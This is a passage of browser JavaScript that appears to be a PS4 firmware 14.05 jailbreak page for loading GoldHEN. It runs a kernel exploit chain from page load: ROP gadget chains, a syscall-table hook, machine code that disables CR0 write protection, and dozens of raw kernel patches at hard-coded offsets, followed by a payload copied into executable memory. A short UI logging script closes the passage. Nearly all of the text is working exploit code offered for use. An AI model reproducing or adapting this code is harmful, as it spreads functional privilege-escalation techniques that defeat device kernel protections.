                                    addFix(fdOf+8n); addFix(fdOf+16n); KF.push(gDoretiK);
                                    var m4=buildFire(KF,"PFIX");
                                    var f1n=rq(fdOf+8n), f2n=rq(fdOf+16n);
                                    ;
                                  } else { ; }
                                  var gbk=window.__GOLDBIN;
                                  if(gbk && gbk.length>1000 && PAY!==0n){
                                    var gEntry=(5+(gbk[1]|(gbk[2]<<8)|(gbk[3]<<16)|(gbk[4]<<24)))>>>0;
                                    RW.setWindow(PAY);
                                    var gwo=Number(PAY-RW.base), gdv=RW.view;
                                    var gi=0; for(;gi+4<=gbk.length;gi+=4){ gdv.setUint32(gwo+gi,(gbk[gi]|(gbk[gi+1]<<8)|(gbk[gi+2]<<16)|(gbk[gi+3]<<24))>>>0,true); }
                                    for(;gi<gbk.length;gi++) gdv.setUint8(gwo+gi,gbk[gi]);
                                    var gchk=0; for(var ck=0;ck<32;ck++) if(gdv.getUint8(gwo+ck)!==gbk[ck]) gchk++;
                                                                        ;
                                    var vmap=(procAddr!==0n)?qw(procAddr+0x168n):null;
                                    var mmin=(vmap)?qw(vmap+0x20n):null, mmax=(vmap)?qw(vmap+0x28n):null;
                                    var hint=(vmap)?qw(vmap+0x120n):null, first=(vmap)?qw(vmap+8n):null;
                                    ;
                                    if(procAddr!==0n && vmap!==null && vmap>0xffff000000000000n){
                                      var validEnt=function(e){ return e!==null && e>0xffff000000000000n && e!==vmap; };
                                      var found=0n, steps=0, mode="hint";
                                      var cur=0n;
                                      if(validEnt(hint)){
                                        var hs=qw(hint+0x20n), he=qw(hint+0x28n);
                                        if(hs!==null && he!==null && hs<he && he<0x1000000000000n) cur=hint;
                                      }
                                      if(cur===0n && validEnt(first)){ cur=first; mode="first"; }
                                      while(cur!==0n && steps<1024){
                                        if(cur===vmap || !validEnt(cur)) break;
                                        var es=qw(cur+0x20n), ee=qw(cur+0x28n);
                                        if(es===null || ee===null || !(es<ee) || ee>=0x1000000000000n) break;
                                        if(PAY>=es && PAY<ee){ found=cur; break; }
                                        if(PAY<es) cur=qw(cur); else cur=qw(cur+8n);
                                        steps++;
                                      }
                                      if(found===0n && validEnt(first)){
                                        cur=first; steps=0; mode="fallback";
                                        while(cur!==0n && steps<1024){
                                          if(cur===vmap || !validEnt(cur)) break;
                                          var es2=qw(cur+0x20n), ee2=qw(cur+0x28n);
                                          if(es2===null || ee2===null || !(es2<ee2) || ee2>=0x1000000000000n) break;
                                          if(PAY>=es2 && PAY<ee2){ found=cur; break; }
                                          if(PAY<es2) break;
                                          cur=qw(cur+8n); steps++;
                                        }
                                      }
                                      var fs=(found!==0n)?qw(found+0x20n):null, fe=(found!==0n)?qw(found+0x28n):null;
                                      ;
                                      if(found!==0n){
                                        var pd=qReadDword(found+0x5cn);
                                        var ew=qw(found+0x58n);
                                        var prot=(pd!==null)?Number(pd&0xffn):-1;
                                        var maxp=(pd!==null)?Number((pd>>8n)&0xffn):-1;
                                        ;
                                        if(pd!==null && ew!==null && (maxp&0x33)===0x33 && (maxp&0x04)===0 && maxp<=0x3f){
                                          var newMax=maxp|0x04;
                                          var newW=(ew & ~(0xffn<<40n)) | (BigInt(newMax)<<40n);
                                          var gPopRaxK=base+0x28e8e5n, gStoreRax=base+0x18ce3bn;
                                          var KST=[gPopRdiK,found+0x58n,0n,gPopRaxK,newW,gStoreRax,0n,gDoretiK];
                                          var mSt=buildFire(KST,"MAXPROT");
                                          var pdn=qReadDword(found+0x5cn);
                                          var maxn=(pdn!==null)?Number((pdn>>8n)&0xffn):-1;
                                          ;
                                          if(maxn===(newMax|0)){
                                            ;
                                            qDoSys(74,PAY,0x200000n,7n,0n,0n);
                                            var mrv=RW.read64(SCR);
                                            ;
                                            if(mrv===0n){
                                              var pda=qReadDword(found+0x5cn);
                                              var prota=(pda!==null)?Number(pda&0xffn):-1;
                                              var maxa=(pda!==null)?Number((pda>>8n)&0xffn):-1;
                                              ;
                                              RW.setWindow(PAY);
                                              var pOff=Number(PAY-RW.base);
                                              for(var pf=0; pf<0x200000; pf+=0x1000){
                                                var pv0=RW.view.getBigUint64(pOff+pf,true);
                                                RW.view.setBigUint64(pOff+pf,pv0,true);
                                              }
                                              var GP=PAY+0x180000n;
                                              var gpOff=Number(GP-RW.base);
                                              var cgi=0;
                                              for(; cgi+4<=gbk.length; cgi+=4){
                                                RW.view.setUint32(gpOff+cgi,(gbk[cgi]|(gbk[cgi+1]<<8)|(gbk[cgi+2]<<16)|(gbk[cgi+3]<<24))>>>0,true);
                                              }
                                              for(; cgi<gbk.length; cgi++) RW.view.setUint8(gpOff+cgi,gbk[cgi]);
                                              ;
                                              var LOWP=PAY+0x1D8000n;
                                              var lowOff=Number(LOWP-RW.base);
                                              var tstub=[0x48,0xb8,0x78,0x56,0x34,0x12,0x00,0x00,0x00,0x00,0x48,0xb9,0x90,0x6c,0x00,0x00,0x00,0x00,0x00,0x00,0x48,0x89,0x01,0x31,0xc0,0xc3];
                                              for(var ts=0; ts<tstub.length; ts++) RW.view.setUint8(lowOff+ts,tstub[ts]);
                                              var GOLDHEN=PAY+0x100200n;
                                              RW.view.setUint8(pOff+0x100200,0xff);
                                              RW.view.setUint8(pOff+0x100201,0x26);
                                              var S661=base+0x1102B70n+661n*0x30n;
                                              var w0=qw(S661), w28=qw(S661+0x28n), origCall=qw(S661+8n);
                                              ;
                                              if(w0!==null && w28!==null){
                                                var new0=(w0 & ~0xffffffffn) | 2n;
                                                var new28=(w28 & 0xffffffffn) | (1n<<32n);
                                                var gPopRaxK=base+0x28e8e5n, gStoreRax=base+0x18ce3bn;
                                                var KARM=[
                                                  gPopRdiK, S661, 0n, gPopRaxK, new0, gStoreRax, 0n,
                                                  gPopRdiK, S661+8n, 0n, gPopRaxK, GOLDHEN, gStoreRax, 0n,
                                                  gPopRdiK, S661+0x28n, 0n, gPopRaxK, new28, gStoreRax, 0n,
                                                  gDoretiK
                                                ];
                                                var mArm=buildFire(KARM,"KARM");
                                                var aN=qReadDword(S661), aC0=qReadDword(S661+8n), aC1=qReadDword(S661+0xcn), aT=qReadDword(S661+0x2cn);
                                                var callv=(aC0!==null && aC1!==null)?((BigInt(aC1)<<32n)|BigInt(aC0)):0n;
                                                var armOk=(aN===2n && aT===1n && callv===GOLDHEN);
                                                ;
                                                var TBODY=PAY+0x100400n;
                                                  RW.setWindow(PAY);
                                                  var pOff2=Number(PAY-RW.base);
                                                  var tbytes=[0x48,0xb8,0x88,0x77,0x66,0x55,0x44,0x33,0x22,0x11,0x48,0xb9,0x80,0x6c,0x00,0x00,0x00,0x00,0x00,0x00,0x48,0x89,0x01,0x31,0xc0,0xc3];
                                                  for(var ti=0; ti<tbytes.length; ti++) RW.view.setUint8(pOff2+0x100400+ti,tbytes[ti]);
                                                  var qCallStub=function(stub,a0,a1,a2,a3,a4){
                                                    a0=qBig(a0); a1=qBig(a1); a2=qBig(a2); a3=qBig(a3); a4=qBig(a4);
                                                    var ch=[bse+0xf7adn,a0,bse+0xbe855n,a1,bse+0x181b00n,a2,bse+0x13e4bn,a3,bse+0x1761991n,a4,bse+0x2ec83n,stub,bse+0x82n,bse+0x181b00n,SCR,bse+0x4826c9n,bse+0x13e4bn];
                                                    putChain(ch);
                                                    ctx1.measureText(String.fromCharCode(Number(qNextCode())));
                                                    return RW.read64(SCR);
                                                  };
                                                  var STUB661=mp+0x1260n;
                                                  var sb0=qReadDword(STUB661);
                                                  ;
                                                  if(armOk && sb0===0x95c0c748n){
                                                    lw(0x6C80n,0n); lw(0x6C88n,0n);
                                                    ;
                                                    var tg=qCallStub(STUB661,TBODY,0n,0n,0n,0n);
                                                    var s0=qReadDword(0x6C80n), s1=qReadDword(0x6C84n);
                                                    var gateOk=(s0===0x55667788n && s1===0x11223344n);
                                                    ;
                                                    var lowOk=false;
                                                    if(gateOk){
                                                      lw(0x6C90n,0n);
                                                      ;
                                                      var lt=qCallStub(STUB661,LOWP,0n,0n,0n,0n);
                                                      var lm=qReadDword(0x6C90n);
                                                      lowOk=(lt===0n && lm===0x12345678n);
                                                      ;
                                                    }
                                                    if(gateOk && lowOk){
                                                      var TF=function(off){return GP+BigInt(off);};
                                                      var put64b=function(arr,v){ for(var pi=0;pi<8;pi++) arr.push(Number((BigInt(v)>>BigInt(8*pi))&0xffn)); };
                                                      ;
                                                      RW.setWindow(GP);
                                                      var p3=Number(GP-RW.base);
                                                      for(var zi=0x4fba8; zi<0x50000; zi++) RW.view.setUint8(p3+zi,0);
                                                      RW.view.setUint16(p3+0x4fba8,0x57d,true);
                                                      ;
                                                      var beforeGate=qReadDword(base+0x527n);
                                                      ;
                                                      var mma=qReadDword(base+0x1fb638n), mmb=qReadDword(base+0x1fb63cn);
                                                      ;
                                                      var pgB=[];
                                                      pgB.push(0x0f,0x20,0xc0);
                                                      pgB.push(0x48,0x25,0xff,0xff,0xfe,0xff);
                                                      pgB.push(0x0f,0x22,0xc0);
                                                      var emitByteK=function(addr,val){ pgB.push(0x48,0xb9); put64b(pgB,addr); pgB.push(0xc6,0x01,val&0xff); };
                                                      var emitWordK=function(addr,val){ pgB.push(0x48,0xb9); put64b(pgB,addr); pgB.push(0x66,0xc7,0x01,val&0xff,(val>>8)&0xff); };
                                                      var emitDwordK=function(addr,val){ pgB.push(0x48,0xb9); put64b(pgB,addr); pgB.push(0xc7,0x01,val&0xff,(val>>8)&0xff,(val>>16)&0xff,(val>>24)&0xff); };
                                                      var emitQwordK=function(addr,val){ pgB.push(0x48,0xb9); put64b(pgB,addr); pgB.push(0x48,0xb8); put64b(pgB,val); pgB.push(0x48,0x89,0x01); };
                                                      var emitQwordRK=function(addr,val){ pgB.push(0x48,0xb9); put64b(pgB,addr); pgB.push(0x48,0xba); put64b(pgB,val); pgB.push(0x48,0x89,0x11); };
                                                      emitDwordK(base+0x527n,0x90909090);
                                                      emitWordK(base+0x52bn,0x9090);
                                                      var cps=[0xacd,0x2be1fd,0x2be241,0x2be2bd,0x2be301,0x2be4ad,0x2be95d,0x2bea2d,0x2be383,0x2beb9d];
                                                      for(var cpi=0;cpi<cps.length;cpi++) emitByteK(base+BigInt(cps[cpi]),0xeb);
                                                      emitWordK(base+0x1b8282n,0xe990);
                                                      emitWordK(base+0x1b8290n,0xe990);
                                                      emitDwordK(base+0x1b82cfn,0x0000e990);
                                                      emitWordK(base+0x1b7cb4n,0xe990);
                                                      emitDwordK(base+0x490n,0);
                                                      emitWordK(base+0x4b5n,0x00eb);
                                                      emitWordK(base+0x4b9n,0x00eb);
                                                      emitByteK(base+0x4c2n,0xeb);
                                                      emitByteK(base+0x1fbacan,0x37);
                                                      emitByteK(base+0x1fbacdn,0x37);
                                                      emitWordK(base+0x629d24n,0x00eb);
                                                      emitWordK(base+0x62a60fn,0x00eb);
                                                      emitWordK(base+0x2fd6bcn,0x04eb);
                                                      emitByteK(base+0x392dd6n,0xeb);
                                                      emitDwordK(base+0x3bf230n,0xc3c03148);
                                                      emitWordK(base+0xab4n,0x26ff);
                                                      emitDwordK(base+0x1102d80n,2);
                                                      emitQwordRK(base+0x1102d88n,base+0xab4n);
                                                      emitDwordK(base+0x1102dacn,1);
                                                      emitWordK(base+0x1b81f3n,0x04eb);
                                                      emitWordK(base+0x1b8203n,0x04eb);
                                                      emitWordK(base+0x1b8223n,0xe990);
                                                      emitWordK(base+0x1b8268n,0xe990);
                                                      if(mma===0x41339f45n) emitByteK(base+0x1fb63an,0x37);
                                                      if(mmb===0xc03133b2n) emitByteK(base+0x1fb63dn,0x37);
                                                      pgB.push(0x48,0x0d,0x00,0x00,0x01,0x00);
                                                      pgB.push(0x0f,0x22,0xc0);
                                                      pgB.push(0x31,0xc0,0xc3);
                                                      RW.setWindow(PAY);
                                                      var pgO=Number(PAY-RW.base)+0x101000;
                                                      for(var pgi=0;pgi<pgB.length;pgi++) RW.view.setUint8(pgO+pgi,pgB[pgi]);
                                                      var pgR=qCallStub(STUB661,PAY+0x101000n,0n,0n,0n,0n);
                                                      var afterGate=qReadDword(base+0x527n);
                                                      var afterGate2=qReadDword(base+0x52bn);
                                                      var v1=qReadDword(base+0x2be1fdn), v2=qReadDword(base+0x2be2bdn);
                                                      var v3=qReadDword(base+0x1b8282n), v4=qReadDword(base+0x1b8290n);
                                                      var v5=qReadDword(base+0x1b82cfn), v6=qReadDword(base+0x1b7cb4n);
                                                      ;
                                                      ;
                                                      var w1=qReadDword(base+0x490n), w2=qReadDword(base+0x4b5n), w3=qReadDword(base+0x4b9n), w4=qReadDword(base+0x4c2n);
                                                      var w5=qReadDword(base+0x1fbacan), w6=qReadDword(base+0x2fd6bcn), w7=qReadDword(base+0x629d24n), w8=qReadDword(base+0x3bf230n);
                                                      ;
                                                      var d1=qReadDword(base+0x1b81f3n), d2=qReadDword(base+0x1b8203n), d3=qReadDword(base+0x1b8223n), d4=qReadDword(base+0x1b8268n);
                                                      var ma2=qReadDword(base+0x1fb638n), mb2=qReadDword(base+0x1fb63cn);
                                                      ;
                                                      var p29=[];
                                                      p29.push(0x0f,0x20,0xc0);
                                                      p29.push(0x48,0x25,0xff,0xff,0xfe,0xff);
                                                      p29.push(0x0f,0x22,0xc0);
                                                      var eB=function(a,v){ p29.push(0x48,0xb9); put64b(p29,a); p29.push(0xc6,0x01,v&0xff); };
                                                      var eW=function(a,v){ p29.push(0x48,0xb9); put64b(p29,a); p29.push(0x66,0xc7,0x01,v&0xff,(v>>8)&0xff); };
                                                      var eD=function(a,v){ p29.push(0x48,0xb9); put64b(p29,a); p29.push(0xc7,0x01,v&0xff,(v>>8)&0xff,(v>>16)&0xff,(v>>24)&0xff); };
                                                      var eQ=function(a,v){ p29.push(0x48,0xb9); put64b(p29,a); p29.push(0x48,0xba); put64b(p29,v); p29.push(0x48,0x89,0x11); };
                                                      eW(base+0x125db1n,0x48eb);
                                                      eW(base+0x125df3n,0x6eb);
                                                      eQ(base+0x125dfbn,0x4a0bf8341n);
                                                      eW(base+0x125e0dn,0x4);
                                                      eD(base+0x125e09n,0xd0878b49);
                                                      eB(base+0x125e0fn,0x0);
                                                      eD(base+0x125e16n,0xb0b78b49);
                                                      eW(base+0x125e1an,0x4);
                                                      eB(base+0x125e1cn,0x0);
                                                      eD(base+0x125e2en,0x40878b49);
                                                      eW(base+0x125e32n,0x5);
                                                      eB(base+0x125e34n,0x0);
                                                      eD(base+0x125e3bn,0x20b78b49);
                                                      eW(base+0x125e3fn,0x5);
                                                      eB(base+0x125e41n,0x0);
                                                      eD(base+0x125e53n,0xc0bf8d49);
                                                      eW(base+0x125e57n,0x0);
                                                      eB(base+0x125e59n,0x0);
                                                      eD(base+0x125e5fn,0xe0bf8d49);
                                                      eW(base+0x125e63n,0x0);
                                                      eB(base+0x125e65n,0x0);
                                                      eD(base+0x125e72n,0xbf8d49);
                                                      eW(base+0x125e76n,0x1);
                                                      eB(base+0x125e78n,0x0);
                                                      eD(base+0x125e7en,0x20bf8d49);
                                                      eW(base+0x125e82n,0x1);
                                                      eB(base+0x125e84n,0x0);
                                                      eW(base+0x125e8fn,0x8b49);
                                                      eB(base+0x125e91n,0xff);
                                                      p29.push(0x48,0x0d,0x00,0x00,0x01,0x00);
                                                      p29.push(0x0f,0x22,0xc0);
                                                      p29.push(0x31,0xc0,0xc3);
                                                      RW.setWindow(PAY);
                                                      var p29o=Number(PAY-RW.base)+0x101000;
                                                      for(var p29i=0;p29i<p29.length;p29i++) RW.view.setUint8(p29o+p29i,p29[p29i]);
                                                      ;
                                                      var p29r=qCallStub(STUB661,PAY+0x101000n,0n,0n,0n,0n);
                                                      ;
                                                      var q1=qReadDword(base+0x125db1n), q2=qReadDword(base+0x125dfbn), q3=qReadDword(base+0x125e09n), q4=qReadDword(base+0x125e8fn);
                                                      ;
                                                      var s11a=qReadDword(base+0x1102d80n), s11b=qReadDword(base+0x1102d88n), s11c=qReadDword(base+0x1102dacn), ab4=qReadDword(base+0xab4n);
                                                      ;
                                                      var q1=qReadDword(base+0x125db1n), q2=qReadDword(base+0x125dfbn), q3=qReadDword(base+0x125e09n), q4=qReadDword(base+0x125e8fn);
                                                      ;
                                                      var mb=[];
                                                      mb.push(0x48,0xb9); put64b(mb,S661); mb.push(0x48,0xb8); put64b(mb,w0); mb.push(0x48,0x89,0x01);
                                                      mb.push(0x48,0xb9); put64b(mb,S661+8n); mb.push(0x48,0xb8); put64b(mb,origCall); mb.push(0x48,0x89,0x01);
                                                      mb.push(0x48,0xb9); put64b(mb,S661+0x28n); mb.push(0x48,0xb8); put64b(mb,w28); mb.push(0x48,0x89,0x01);
                                                      mb.push(0x48,0xb8); put64b(mb,TF(0x1653n));
                                                      mb.push(0x48,0x83,0xec,0x08,0xff,0xd0,0x48,0x83,0xc4,0x08,0x48,0xba); put64b(mb,PAY+0x102000n);
                                                      mb.push(0x89,0x02,0x31,0xc0,0xc3);
                                                      RW.setWindow(PAY);
                                                      var mo=Number(PAY-RW.base)+0x101000;
                                                      for(var mi=0;mi<mb.length;mi++) RW.view.setUint8(mo+mi,mb[mi]);
                                                      ;
                                                      var mr=qCallStub(STUB661,PAY+0x101000n,0n,0n,0n,0n);
                                                      RW.setWindow(PAY);
                                                      var mval=RW.view.getUint32(Number(PAY-RW.base)+0x102000,true);
                                                      ;
                                                    } else { ; }
                                                  } else { ; }
                                              } else { ; }
                                            } else { ; }
                                          } else { ; }
                                        } else { ; }
                                      } else { ; }
                                    } else { ; }
                                  } else { ; }
                                  qDoSys(6, 3n, 0n, 0n, 0n, 0n);
                                  var __rvClose=RW.read64(SCR);
                                  ;
                                  qDoSys(41, logFd, 0n, 0n, 0n, 0n);
                                  var __rvDup=RW.read64(SCR);
                                  ;
                                  try{ window.__hold=[keep,pool,dv,srcView]; }catch(e){}
                                  var __hb=0;
                                  setInterval(function(){ __hb++; try{ ; }catch(e){} }, 1000);
                                  ;
                                  ;
                                } else {
                                  ;
                                }
                              } else {
                                ;
                              }
                                                        } else {
                              ;
                            }
                          })();
                        }
                      }
                    } else {
                      ;
                      acAtt++;
                      if(acCanRetry){ try{ sessionStorage.setItem("x1408s_try",""+acAtt); }catch(e){ acCanRetry=false; } }
                      plog("X1408S-RETRY","attempt="+acAtt);
                      if(acCanRetry && acAtt<5){ setTimeout(function(){ location.reload(); }, 600); }
                    }
                    ;
                    return;
                  }
                  plog("X1408S-DONE","ok");
                  return;
                } else {
                  
                  plog("X1408S-WORKER-READY","gadget scan incomplete; skipped fire");
                }
              }catch(e){ plog("X1408S-WORKER-ERR",String(e)+" | "+(e&&e.stack?String(e.stack):"")); }
            }
            plog("X1408S-START","pg="+pg398);
            workerProbe398();
                      }catch(e){ plog("X1408S-RWERR",String(e)); }
        }
      }
    }
  }catch(e){ plog("X1408S-ERR", String(e)); }
}

var __started=false;
function __go(){ if(__started) return; __started=true; try{ var b=document.getElementById("b"); b.className="off"; b.disabled=true; }catch(e){} setTimeout(run,0); }
var __bb=document.getElementById("b"); if(__bb){__bb.onclick=__go;}
setTimeout(__go,1200);



/* Second inline script: local UI/log handling */

(function () {
  var logEl = document.getElementById("out") || document.getElementById("log");
  var stEl = document.getElementById("hdr-st");
  var barEl = document.getElementById("bar");
  var fillEl = document.getElementById("fill");
  var btn = document.getElementById("b");
  var goldBtn = document.getElementById("btn-hen");
  var lines = [];
  var LOGMAX = 400;
  var origPlog = window.plog;

  function setSt(text, cls) {
    if (!stEl) return;
    stEl.textContent = text;
    stEl.className = "st" + (cls ? " " + cls : "");
  }
  function classFor(text) {
    if (/FAIL|ERROR|THREW|MISMATCH|WRONG|MISSING|TIMEOUT|ABORT|NOMATCH|MISS\b|SKIP|NOWIN/i.test(text)) return "bad";
    if (/RETRY|WARN|NO WIN/i.test(text)) return "warn";
    if (/DONE|OK|PROVEN|READY|PASS|HIT|WIN|FOUND/i.test(text)) return "ok";
    return "";
  }
  function addLine(text, forceCls) {
    lines.push(text);
    if (lines.length > LOGMAX) lines.shift();
    if (!logEl) return;
    var row = document.createElement("div");
    row.textContent = text;
    var cls = forceCls || classFor(text);
    if (cls) row.className = cls;
    logEl.appendChild(row);
    while (logEl.childNodes.length > LOGMAX) logEl.removeChild(logEl.firstChild);
    logEl.scrollTop = logEl.scrollHeight;
  }
  function statusFor(tag, detail) {
    var s = tag + " " + (detail || "");
    if (tag === "X1408S-DONE") {
      setSt("DONE", "ok");
      if (barEl) barEl.className = "ok";
      if (fillEl) fillEl.style.width = "100%";
      if (goldBtn) goldBtn.textContent = "GOLDHEN // LOADED";
      addLine("GOLDHEN  GoldHEN launched", "ok");
      return;
    }
    if (/ERR|FAIL|ABORT|MISS|NOMATCH|THREW|MISMATCH/i.test(tag + " " + s)) {
      setSt(/RETRY|NOWIN/.test(tag) ? "RETRY" : "FAIL", "bad");
      if (barEl) barEl.className = "bad";
      return;
    }
    if (/^X1408S-(IFRAME|FONT|FACE2|S1|HIT|WARM|FREED|STR|ACC|VT|CANDS|FOUND|PRE|CF|PTR|WIN|CHAIN|BUF|OFF|PATCH1|API|TEST|JSCELL|SLOTS|VER)/.test(tag)) {
      setSt("KERNEL", "run");
    } else if (/^X1408S-(WORKER|MC|SCAN|RIG|G-T|WENTER|DCE|GOLDFETCH|PIVOT|MAIN)/.test(tag)) {
      setSt("KERNEL", "run");
    } else if (/^X1408S-/.test(tag)) {
      setSt("RUN", "run");
    }
  }

  window.plog = function (tag, detail) {
    try {
      if (origPlog) origPlog(tag, detail);
    } catch (e) {}
    var text = String(tag || "") + (detail === undefined || detail === null || detail === "" ? "" : "  " + String(detail));
    addLine(text);
    try { statusFor(String(tag || ""), detail); } catch (e) {}
};

  // Preserve the retry counter across the page's own reload.
  try {
    window.__ghAttempt = (parseInt(sessionStorage.getItem("x1408s_try") || "0", 10) || 0) + 1;
  } catch (e) { window.__ghAttempt = 1; }

  var m = /PlayStation/.test(navigator.userAgent || "");
  setSt("READY", "");
  addLine("GOLDHEN  Exlpo GOLDHEN  //  PS4 14.05  //  GoldHEN v2.4b19.3", "dim");
  addLine("GOLDHEN  app " + (m ? "PS4 browser" : navigator.userAgent || "browser") + "  //  attempt " + window.__ghAttempt, "dim");
  addLine("GOLDHEN  autostart - wait, do not close or reload", "dim");

  if (btn) {
    btn.addEventListener("click", function () {
      setSt("RUN", "run");
      addLine("GOLDHEN  autostart - wait, do not close or reload", "dim");
    });
  }
  window.addEventListener("error", function (e) {
    addLine("JS-ERR  " + (e && e.message ? e.message : "error"), "bad");

  });

})();
